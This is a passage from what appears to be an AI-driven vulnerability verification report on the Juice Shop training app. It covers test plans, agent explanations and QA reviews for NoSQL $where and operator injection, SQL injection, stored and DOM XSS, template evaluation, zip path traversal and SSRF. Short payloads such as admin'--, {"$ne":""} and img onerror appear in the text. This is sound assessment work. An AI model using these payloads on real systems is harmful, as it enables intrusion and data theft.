The trackOrder.ts handler concatenates req.params.id unsanitized into a MarsDB $where JavaScript predicate (this.orderId === '<id>'). Using a real order id as baseline (from an admin-readable order), injected true predicates (851997===851997, 856882!==851997) kept the matched order's totalPrice visible in the response, while false predicates (851997===856882, 856882!==856882) suppressed it entirely (shorter 98-byte 'no data' response), repeated twice for stability. This demonstrates attacker-controlled boolean injection into the $where JS sink, confirming CWE-943 at trackOrder.ts:18 for an unauthenticated caller.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-041 · location routes/showProductReviews.ts:36 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/:id/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 7
  path: /rest/products/:id/reviews
  hypothesis: The id path param is concatenated unquoted into a MongoDB $where JS predicate; if the noSqlCommandChallenge
    truncation path is active, injecting additional JS boolean predicates after the numeric id changes which reviews
    are returned, while false predicates suppress all reviews.
```

**Test agent's explanation** (not proof)

```text
The route concatenates the path id unquoted into a MongoDB $where JS predicate. Injecting '1 && (true-predicate)' consistently returns the same reviews as baseline (status 200, length 429), while '1 && (false-predicate)' consistently returns an empty review list (status 200, length 30), across two repeated true/false pairs and two independent predicate formulations. This stable behavioral split, with no other input changed, confirms server-side JS predicate evaluation of attacker-controlled input in the $where clause, matching the CWE-943 finding at showProductReviews.ts:36.
```

**Other observations** (not verified)

```text
The ' and " control-character probe triggered an engine error (step 4), consistent with unsanitized string concatenation into the $where expression, though the balanced counterpart could not be sent due to path-ambiguity refusal (step 5).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-041: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-041-cf7b35d1fea5c8fd-nosql-javascript-injection-in-where-predicates-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-041-b045b630739bd45c-nosql-javascript-injection-in-where-predicates-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-096"></a>
<details>
<summary>T-096: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 8
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 16
  path: /rest/products/reviews
  hypothesis: The id field accepts a MongoDB-style operator object instead of a literal string; an operator that
    matches many documents (e.g. $ne against an empty string) combined with multi:true overwrites the message of
    reviews not authored by account-1, unlike a literal non-matching id.
```

**Test agent's explanation** (not proof)

```text
The control-character probe on the id field (routes/updateProductReviews.ts:18) proves that req.body.id is parsed as a MongoDB-style operator object rather than a literal string: an unbalanced $regex operator causes a backend engine error (500, engine_error=true), while the balanced counterpart with the same operator succeeds (200, engine_error=false), reproduced twice. This confirms the sink interprets arbitrary operator objects supplied by an authenticated user as the update's _id predicate without validation, matching the finding's described mechanism (absent-at-sink ownership/type check feeding a multi:true update).
```

**Other observations** (not verified)

```text
The boolean behavioral-difference experiment (plan step 16) could not isolate a clean true/false split because the fixed response body (length 41, the write's own JSON ack) and the unchanged reviews list made the observation ambiguous for a positive confirmation beyond the engine-error proof already obtained.
A full demonstration of cross-account message overwrite (account-2's review being rewritten) was not separately executed in this session; the engine-level proof that id is treated as an unvalidated operator object is sufficient to confirm the injection primitive described by the finding.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-096-nosql-operator-injection-in-review-update-http-2.png`, `evidence/T-096-nosql-operator-injection-in-review-update-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-095"></a>
<details>
<summary>T-095: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 10
  path: /rest/products/reviews
  hypothesis: Posting id as a NoSQL operator object ($ne) instead of a string matches and likes an unintended review
    record, proving operator injection in the _id selector.
- step: 16
  path: /rest/products/reviews
  hypothesis: Posting id as a NoSQL operator object ($in/$nin) instead of a string matches and likes review 6cG9R8jqsbqqnK4Br
    (currently unliked, likesCount 0) without naming it directly, proving operator injection in the _id selector.
```

**Test agent's explanation** (not proof)

```text
The finding claims that posting id as a NoSQL operator object ($ne/$in) instead of a string lets one request match and like a review record other than the one targeted, due to the unchecked selector at likeProductReviews.ts:25. The control-character probe (steps 4-7) found no engine error, so sql/nosql error-based confirmation was unavailable. Two operator_challenge=nosql boolean experiments (steps 9-14 and 16-20) were run, but in both cases the generated 'positive' control reuses the same _id value the baseline request had just liked immediately before it. Because the handler's likedBy-dedup guard returns 403 'Not allowed' whenever the authenticated user has already liked the resolved review, the observed 403 on the true-condition control is explained by that dedup guard and is uninformative about whether the $in operator matched via the _id selector. This confound was flagged by QA feedback (step 15) and persisted into the revised plan (step 16) because the tool always issues baseline immediately before positive against the same id, so no clean true/false split distinguishing operator-matching from dedup was achieved within the remaining budget. No comparable successful (200) response was obtained for a true-condition operator control, so the behavioural-difference proof required by the finding's proof method was not established. The static sink (direct use of req.body.id in findOne/update with no type check) remains unverified at runtime.
```

**Other observations** (not verified)

```text
Source at routes/likeProductReviews.ts:25 shows req.body.id used unchecked in findOne/update _id selectors (step 1), consistent with the finding's described mechanism but not runtime-confirmed.
Control-character probe on the id input produced no engine error distinguishing break/balance pairs (steps 4-7).
Both boolean experiments' true-condition controls returned 403 'Not allowed' (steps 13, 19), which is explained by the per-user likedBy-dedup guard rather than disproving or confirming operator injection, since the generated positive value duplicated the immediately preceding baseline's liked id.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 13, where control 'true #1' was refused (HTTP 403)
Experiment without proof: the controls stopped at step 19, where control 'true #1' was refused (HTTP 403)
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 11 (observed). Baseline POST with real id string successfully liked review hgPbi842q2S6cFL6T, confirmed by step 12 read, establishing the normal-path behavior before the operator control was attempted.
QA interpretation from review 1. Step 13 (open). The $in-wrapped true-condition control against the same already-liked review returned 403 Not allowed, but this is explained by the likedBy dedup check triggered by the prior baseline write, not by absence of operator injection; whether an operator object actually matches a different/unliked record remains untested.
QA interpretation from review 2. Step 13 (open). True-condition control {"$in":["hgPbi842q2S6cFL6T"]} returned 403, but account-1 had already liked that same review in step 11, so the result is explained by the dedup guard, not by absence of operator matching.
QA interpretation from review 2. Step 19 (open). Revised true-condition control {"$in":["6cG9R8jqsbqqnK4Br"]} again returned 403 after account-1 had just liked that same review in step 17, repeating the same confound the QA round flagged.

Both true-condition operator controls (steps 13 and 19) were run with account-1 against a review that account-1 had just liked in the immediately preceding baseline write, so the 403 'Not allowed' reflects the likedBy-dedup guard rather than disproving operator matching. This confound was identified by QA after round 1 but the revised plan in step 16 repeated the identical pattern (like 6cG9R8jqsbqqnK4Br as baseline in step 17, then test $in against the same id in step 19), so it was never actually broken.
Follow-up question: With account-2 (who has not liked either review), can a true-condition control such as {"id":{"$in":["<real _id already liked by account-1>"]}} be sent, so a 200 with incremented likesCount/likedBy would cleanly show operator matching without the dedup guard interfering, while a false-condition control with a non-existent id is expected to 404?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-043"></a>
<details>
<summary>T-043: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The search query param q is rendered via innerHTML without sanitization, allowing injected <img onerror> to execute arbitrary JS in the victim's browser. Browser_check confirmed the marker alert executed when visiting /#/search?q=<payload>.
```

**Other observations** (not verified)

```text
Derived request: GET /#/search, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:179 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: GET /#/hacking-instructor, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:183 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-043-dom-xss-from-search-query-parameter-http-1.png`, `evidence/T-043-dom-xss-from-search-query-parameter-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-107"></a>
<details>
<summary>T-107: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Registered a user with an HTML/img payload in the email field via POST /api/Users (step 3), stored as-is by the server. When admin-1 viewed /#/administration, the component bound user.email via bypassSecurityTrustHtml to innerHTML, executing the injected onerror handler and firing alert('vrf78720d086'.concat('2ac16952')) confirmed by the proof browser (step 4), proving stored XSS in the admin view.
```

**Other observations** (not verified)

```text
Email field accepted raw HTML/script with no server-side sanitization.
Own test record: created with POST /api/Users, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: GET /#/administration, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:80 registers this page for a component of frontend/src/app/administration/administration.component.ts
Derived request: POST /api/Users, resolved from the source for the write the agent sends or names. Reason: server.ts:438 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no screenshot was cleared: its page text held a credential value or marker-file content, or could not be read).
```

</details>

<a id="details-t-109"></a>
<details>
<summary>T-109: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). Agent's claim: The backend /rest/track-order/{id} endpoint reflects the attacker-supplied id unsanitized (step 5), matching the sink described where bypassSecurityTrustHtml wraps orderId in the component. However, repeated browser_check attempts (steps 4, 6, 7) against the Angular route with the required alert payload, both percent-encoded and raw, all returned executed:false with no dialogs, so client-side execution of the required marker could not be demonstrated.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/track-order/%3Cimg%20src=x%20onerror=alert(1)%3E, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: GET /#/track-result, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:191 registers this page for a component of frontend/src/app/track-result/track-result.component.ts
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). Backend /rest/track-order/{id} reflects the attacker-supplied id unsanitized in the JSON orderId field, establishing the input reaches the described source.
QA interpretation from review 1. Step 4 (open). browser_check on the evidenced route with the percent-encoded marker payload showed executed:false and no dialogs; execution in the browser was not observed.
QA interpretation from review 1. Step 6 (open). A repeat browser_check with a longer wait still showed executed:false, no dialogs, and no matching execution contexts.
QA interpretation from review 1. Step 7 (open). A third browser_check using an unencoded payload variant also showed executed:false, confirming non-execution was consistent across encodings, but leaving the cause (template binding vs. blocking) unexamined.
QA interpretation from review 2. Step 5 (observed). Backend /rest/track-order/{id} echoes the attacker-supplied payload unsanitized in the JSON response, confirming server-side reflection.
QA interpretation from review 2. Step 7 (open). Browser_check with raw and encoded payloads against the Angular route consistently shows executed:false with no dialogs; cause (template binding, data flow gating, or actual mitigation) is not yet isolated since the rendered template/binding was never inspected.

The test still has not read track-result.component.html to confirm how results.orderNo is bound into the DOM. Three browser_check attempts (steps 4,6,7) all returned executed:false despite the backend confirmed echoing the unsanitized payload (step 5) and the component calling bypassSecurityTrustHtml (step 1). Without confirming the template renders results.orderNo via innerHTML, non-execution could be due to a template mismatch or the Angular app's live call not actually populating results.data[0] for this id, rather than mitigation.
Follow-up question: Can the track-result.component.html template be read to confirm the binding of results.orderNo, and can a browser_check be tried with an id that the live API call actually resolves to a result, to rule out the response not populating results.data[0] in the running app?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-001"></a>
<details>
<summary>T-001 · location frontend/src/app/last-login-ip/last-login-ip.component.ts:40: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
The sink (last-login-ip.component.ts:40) renders lastLoginIp via innerHTML with bypassSecurityTrustHtml. The write path (routes/saveLoginIp.ts) sets lastLoginIp from the 'true-client-ip' request header, sanitizing it via security.sanitizeSecure() unless httpHeaderXssChallenge is enabled (unknown runtime config), in which case it is stored unsanitized. Proving this finding requires sending a login/related request with a custom 'true-client-ip' header carrying the marker payload, then viewing /last-login-ip as a second identity. The available http_request tool does not support custom headers (only path/params/json/form/role), and no alternate route or form field exists to set this header value through the application's own UI (it is not a normal form input). Without the ability to set this specific header, the write step that would store the attacker-controlled value cannot be executed, so the stored-XSS chain cannot be exercised end-to-end. This is a missing tool capability for this specific route, not evidence of a working or non-working control, so no negative determination is warranted either.
```

**Other observations** (not verified)

```text
routes/saveLoginIp.ts reads req.headers['true-client-ip'] and only sanitizes it via security.sanitizeSecure() when httpHeaderXssChallenge is not enabled; the exact-match check against a fixed iframe payload only toggles challenge-solved state and does not gate sanitization.
The http_request tool schema offers no header parameter, so the required 'true-client-ip' header cannot be sent by any available action for this finding.
No derive_request evidence exists for an alternate route that would let this header's value be set without direct header control.
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 2 (observed). saveLoginIp.ts shows sanitizeSecure() is only invoked in the else branch when httpHeaderXssChallenge is disabled; when enabled, the header value is stored as lastLoginIp without sanitization regardless of its content, not only when it exactly matches the specific challenge payload.
QA interpretation from review 1. Step 2 (open). The default/runtime state of httpHeaderXssChallenge (enabled or not) in the tested configuration was not established, leaving open whether the unsanitized write path is actually reachable.
QA interpretation from review 2. Step 2 (observed). routes/saveLoginIp.ts shows sanitizeSecure applies only when challenge disabled; when httpHeaderXssChallenge is enabled, raw header value is stored directly without sanitization for any value, not just the specific challenge payload.
QA interpretation from review 2. Step 1 (open). The login-time write path that copies lastLoginIp into the JWT claim consumed by the frontend sink was never read, leaving the full attacker-to-sink chain unconfirmed.

The rationale mischaracterizes routes/saveLoginIp.ts: sanitizeSecure() only runs when httpHeaderXssChallenge is disabled. When enabled, ANY true-client-ip header value is stored unsanitized -- the exact-match check against the iframe payload only toggles the challenge-solved flag, it does not gate sanitization. The inconclusive verdict treats the write blocked solely by header-setting tooling, without first checking whether httpHeaderXssChallenge is active, which determines if the unsanitized path is reachable.
Follow-up question: What is the runtime state of challenges.httpHeaderXssChallenge in this target, and if active, does any true-client-ip value get persisted without sanitization?

The verdict stops at 'http_request does not support custom headers' without using check_prerequisite or derive_request to see whether another available action can attach the true-client-ip header, which is the blocking factor for exercising the write step.
Follow-up question: Does derive_request or any other listed action support supplying a custom true-client-ip header on a request to /rest/saveLoginIp or the login flow, so the write step can be attempted before concluding the capability is unavailable?
```

</details>
<details>
<summary>T-001 · location frontend/src/app/search-result/search-result.component.ts:113: test plan, the test agent's explanation, technical QA</summary>

**Other observations** (not verified)

```text
Evidence rendering stopped at the execution deadline; screenshots may be missing.
Own test record: created with POST /api/Products, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: GET /#/search, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:179 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: GET /#/hacking-instructor, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:183 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: POST /api/Products, resolved from the source for the write the agent sends or names. Reason: server.ts:399 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-001: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>

<a id="details-t-108"></a>
<details>
<summary>T-108: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding only declares POST /rest/user/data-export as its route. Proving the DOM XSS requires storing a markup marker in a field (review/profile) that later appears in the export's userData. The only source route that stores review content (POST /rest/products/:id/reviews) is not evidenced as part of this finding's declared routes or its local imports, so derive_request for it was refused (VER-008). Without an evidenced write route to seed the stored payload, the test lacks a required prerequisite: there is no way within this finding's scope to get attacker-controlled markup into userData.reviews/memories/orders to then trigger document.write via POST /rest/user/data-export. No http_request to the data-export route with a stored payload could be executed, and no browser_check of an executed marker was obtained.
```

**Other observations** (not verified)

```text
routes/dataExport.ts confirms userData.reviews/memories/orders are read from stored DB records and returned as res.send({userData: JSON.stringify(...)}), consistent with the sink at data-export.component.ts:72 calling document.write(this.userData).
The only write needed to seed a stored marker (POST /rest/products/:id/reviews) was refused as out-of-scope for this finding (steps 8-9), leaving no evidenced path to store attacker content for the data-export sink.
No proof requiring browser-executed alert could be obtained without the missing prerequisite.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). routes/dataExport.ts confirms userData.reviews/orders/memories are built from stored collection fields (message, author, caption, etc.) and returned as JSON, which the client then passes unsanitized to document.write — establishing the sink is reachable with attacker-influenced data if that data can be seeded.
QA interpretation from review 1. Step 9 (open). derive_request for the review-creation route (which stores the message field later read into userData.reviews) was refused as out of this finding's declared evidence/routes, leaving the prerequisite of seeding a markup marker into export data unmet within scope.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-099"></a>
<details>
<summary>T-099: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires injecting markup via the custom 'true-client-ip' HTTP header into routes/saveLoginIp.ts, which only persists the header value unsanitized when challenges.httpHeaderXssChallenge is enabled (confirmed by source read in step 1). The http_request tool schema exposes no mechanism to set arbitrary custom headers (only role, method, path, params, json, form, prerequisite) and custom headers are explicitly stated as unavailable capability for this environment. Step 3 confirms the endpoint is reachable and returns the user's current lastLoginIp (an unmodified IP, no payload), establishing that without the header-setting capability no payload can be delivered to the vulnerable code path. No alternative evidenced route accepts this input (saveLoginIp.ts has no other input vector for lastLoginIp besides the true-client-ip header or socket remoteAddress). This is a missing capability/prerequisite, not a negative test result, so the finding remains unproven rather than disproven.
```

**Other observations** (not verified)

```text
routes/saveLoginIp.ts:32 shows the vulnerable logic is gated behind utils.isChallengeEnabled(challenges.httpHeaderXssChallenge) and reads from req.headers['true-client-ip']
The available http_request tool has no parameter to set custom headers, making it impossible to exercise the vulnerable input path
GET /rest/saveLoginIp as account-1 succeeded (step 3) returning the stored lastLoginIp unchanged, confirming the endpoint works but no payload could be sent
Prerequisite read: GET /rest/saveLoginIp, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 1 (observed). Source confirms vulnerable code path exists: unsanitized true-client-ip header stored to lastLoginIp only when httpHeaderXssChallenge flag is enabled.
QA interpretation from review 1. Step 1 (open). Runtime reachability (flag state) and ability to set the required header were never empirically tested, only inferred from static notes.
QA interpretation from review 2. Step 1 (observed). Source confirms saveLoginIp.ts only sanitizes true-client-ip via sanitizeSecure in the else branch; the if-branch (httpHeaderXssChallenge enabled) stores it unsanitized, matching the finding.
QA interpretation from review 2. Step 3 (open). GET without a custom header returned the user's existing plain lastLoginIp (172.18.0.1); this does not establish whether httpHeaderXssChallenge is enabled nor whether any payload delivery path exists.

The vulnerable branch in saveLoginIp.ts only executes when challenges.httpHeaderXssChallenge is enabled; sanitizeSecure runs otherwise. The test never used check_prerequisite (or any other action) to determine the actual state of this flag in the running target. Step 3 only shows a GET without a custom header returns the existing plain IP, which is equally consistent with the flag being disabled (sanitize path) or enabled (no payload sent) — it does not distinguish the two, and the verdict rationale does not address this gap.
Follow-up question: Does check_prerequisite (or an equivalent evidenced read) confirm whether httpHeaderXssChallenge is enabled on this running instance, independent of the header-injection capability limitation?

The test concluded the http_request tool cannot set arbitrary headers based solely on the tool schema and verification_context notes, without making a single http_request attempt that includes a headers-like field or alternate parameter to empirically confirm this. The prior feedback round explicitly asked for this and it was not performed before reasserting the inconclusive verdict.
Follow-up question: Was any http_request attempted with a 'true-client-ip' value placed in any available field (e.g., as a header, query param, or body field name matching the header) to empirically verify no capability exists to influence it, rather than inferring purely from the schema and notes?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-088"></a>
<details>
<summary>T-088: test plan, the test agent's explanation, evidence review</summary>

**Other observations** (not verified)

```text
Prerequisite read: GET /redirect?to=https://vrfddc5963adc57f956.invalid/?vrfddc5963a=https://github.com/juice-shop/juice-shop, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: POST /rest/memories, resolved from the source before the test. Reason: server.ts:342 registers it for a handler of lib/insecurity.ts
Derived request: GET /api/Users, resolved from the source before the test. Reason: server.ts:393 registers it for a handler of lib/insecurity.ts
Derived request: POST /api/Products, resolved from the source before the test. Reason: server.ts:399 registers it for a handler of lib/insecurity.ts
Derived request: POST /api/Challenges, resolved from the source before the test. Reason: server.ts:403 registers it for a handler of lib/insecurity.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="run-plan"></a>

## Appendix: run plan

Made by the model before the first test. It set the order and gave each test agent a starting point; it is not evidence.

The run first verifies unauthenticated critical SQLi and server-side code-evaluation/RCE paths with clear single requests, then checks unauthenticated file-serving and path-traversal weaknesses, then NoSQL predicate injections, then the large cluster of IDOR/missing-authorization findings across baskets, users, addresses, products and complaints (deduplicating repeated findings against the same endpoint), and finally the harder-to-confirm information-exposure, masked-email, and client-side…

Shared preparation:

- Create and authenticate account-1 and account-2 as two distinct registered users before basket/profile/address/review tests.: T-050, T-068, T-069, T-070, T-037, T-063, T-060, T-133, T-061, T-096, T-095, T-062, T-074, T-076, T-080, T-075, T-018, T-134, T-119, T-135, T-136
- Give account-2 a populated basket (with at least one item) for cross-account basket/coupon/checkout tests.: T-050, T-068, T-069, T-070, T-037, T-063, T-060, T-133, T-075
- Capture and decode a valid JWT from a normal login for inspection.: T-011, T-123
- Use the available proof browser and marker file to observe client-side script execution / redirection for XSS and open-redirect checks.: T-043, T-109, T-001, T-107, T-108, T-099, T-088

| Finding | Approach | Needs | After |
| --- | --- | --- | --- |
| T-011 SQL injection in login credential query — routes/login.ts:34 | As unauthenticated caller, POST /rest/user/login with email containing a SQL comment payload (e.g. admin'--) and any password; observe whether the response returns a valid JWT for the admin account without the correct password. | known admin or victim email | - |
| T-002 SQL injection in product search query — routes/search.ts:23 | As unauthenticated caller, GET /rest/products/search?q=&lt;UNION SELECT payload&gt;; observe whether response includes Users table data such as emails/hashes not belonging to products. | - | - |
| T-034 SQL injection in product search query — routes/search.ts:23 | Same request and payload as T-002 against GET /rest/products/search; reuse that result rather than repeating the test. | - | T-002 |
| T-012 Code execution — routes/userProfile.ts:65 | As account-1, POST /profile with username set to #{7*7}, then GET /profile; observe whether response shows 49 or an error indicating server-side eval executed the expression. | - | - |
| T-059 Server-side eval of stored username — routes/userProfile.ts:65 | Same POST /profile then GET /profile steps as T-012; reuse that result, same sink and route. | - | T-012 |
| T-079 Template injection — routes/userProfile.ts:90 | Same POST /profile then GET /profile steps as T-012, but note result as template-injection (pug compile) vs eval; reuse T-012 observation. | - | T-012 |
| T-042 Input compiled as template source — routes/userProfile.ts:90 | Same POST /profile then GET /profile steps as T-012; reuse that result. | - | T-012 |
| T-035 Attacker-controlled order lines evaluated in notevil — routes/b2bOrder.ts:23 | As account-1, POST /b2b/v2/orders with orderLinesData containing a notevil sandbox-escape probe (e.g. constructor access to process); observe whether response or timing shows code execution outside the vm or just a bounded 2s delay from a loop. | - | - |
| T-047 Unauthenticated log and encryption key file serving — routes/logfileServer.ts:14 | As unauthenticated caller, GET /support/logs and GET /encryptionkeys to list directories, then GET a listed file; observe whether log or key content is returned without any login prompt. | - | - |
| T-048 Unauthenticated directory listing of keys and access logs — server.ts:300 | Same GET /encryptionkeys directory listing as T-047; reuse that result. | - | T-047 |
| T-071 Encryption key files are served without authentication or role — server.ts:301 | Same GET /encryptionkeys/:file download as T-047; reuse that result. | - | T-047 |
| T-072 Server log files are served without authentication or role check — server.ts:306 | Same GET /support/logs/:file download as T-047; reuse that result. | - | T-047 |
| T-046 Key, log and quarantine directories served without file — routes/keyServer.ts:14 | Using the file names found in T-047, additionally GET /ftp/quarantine/:file as unauthenticated caller; observe whether quarantine content is also served without auth. | - | T-047 |
| T-113 FTP allow-list bypass — routes/fileServer.ts:32 | As unauthenticated caller, GET /ftp/secret.bak%00.md (or similar null-byte suffix); observe whether a non-.md/.pdf file is served, bypassing the extension allow-list. | - | - |
| T-033 Zip upload extraction allows path traversal file write — routes/fileUpload.ts:34 | As unauthenticated caller, POST /file-upload with a zip containing an entry path like ../../ftp/legal.md; then check via GET /ftp/legal.md whether its content was overwritten with attacker content. | marker content to write | - |
| T-032 Zip entry path traversal on complaint upload — routes/fileUpload.ts:34 | Same POST /file-upload zip-traversal request as T-033; reuse that result. | - | T-033 |
| T-045 Request-controlled layout and path enable local file read | As account-1 (logged-in cookie), POST /dataerasure with layout set to a sensitive server file path (not matching the denylist substrings); observe whether response content reflects that file's data. | - | - |
| T-112 Layout file read guarded only by a blocklist — routes/dataErasure.ts:104 | Same POST /dataerasure layout request as T-045; reuse that result, checking the 100-char truncated output for file content. | - | T-045 |
| T-053 Server-side request forgery — routes/profileImageUrlUpload.ts:24 | As account-1, POST /profile/image/url with imageUrl pointing to the callback listener (or a local-only address); observe the callback listener for an inbound request and check the stored profile image for fetched content. | callback listener (available) | - |
| T-040 NoSQL JavaScript predicate injection — routes/showProductReviews.ts:36 | As unauthenticated caller, GET /rest/products/:id/reviews with id containing a MarsDB $where sleep expression (e.g. breaking out with a quote); observe response latency to confirm expression execution. | - | - |
| T-041 NoSQL JavaScript injection in $where predicates | As unauthenticated caller, GET /rest/track-order/:id with id containing a $where breakout returning other orders; observe whether an order not matching the literal id is returned. Also reuses T-040 observation for the reviews route. | - | T-040 |
| T-095 NoSQL operator injection in review like — routes/likeProductReviews.ts:25 | As account-1 (logged-in), POST /rest/products/reviews with id set to {"$ne":""} instead of a string; observe whether a review not belonging to the targeted id gets its like count/likedBy changed. | - | - |
| T-096 NoSQL operator injection in review update — routes/updateProductReviews.ts:18 | As account-1, PATCH /rest/products/reviews with id as an operator object (e.g. {"$ne":""}) and a new message; observe whether reviews other than the intended one (including account-2's) are overwritten. | a review authored by account-2 | - |
| T-061 Review update lacks ownership check — routes/updateProductReviews.ts:18 | Same PATCH /rest/products/reviews request type as T-096, but target account-2's specific review _id directly as account-1; observe whether its message is overwritten without ownership check. Reuses T-096 setup. | a review authored by account-2 | T-096 |
| T-050 Basket read, checkout and coupon not bound to caller — routes/basket.ts:19 | As account-1, GET /rest/basket/:id using account-2's basket id; observe whether account-2's basket contents are returned to account-1. | account-2 has a basket with items | - |
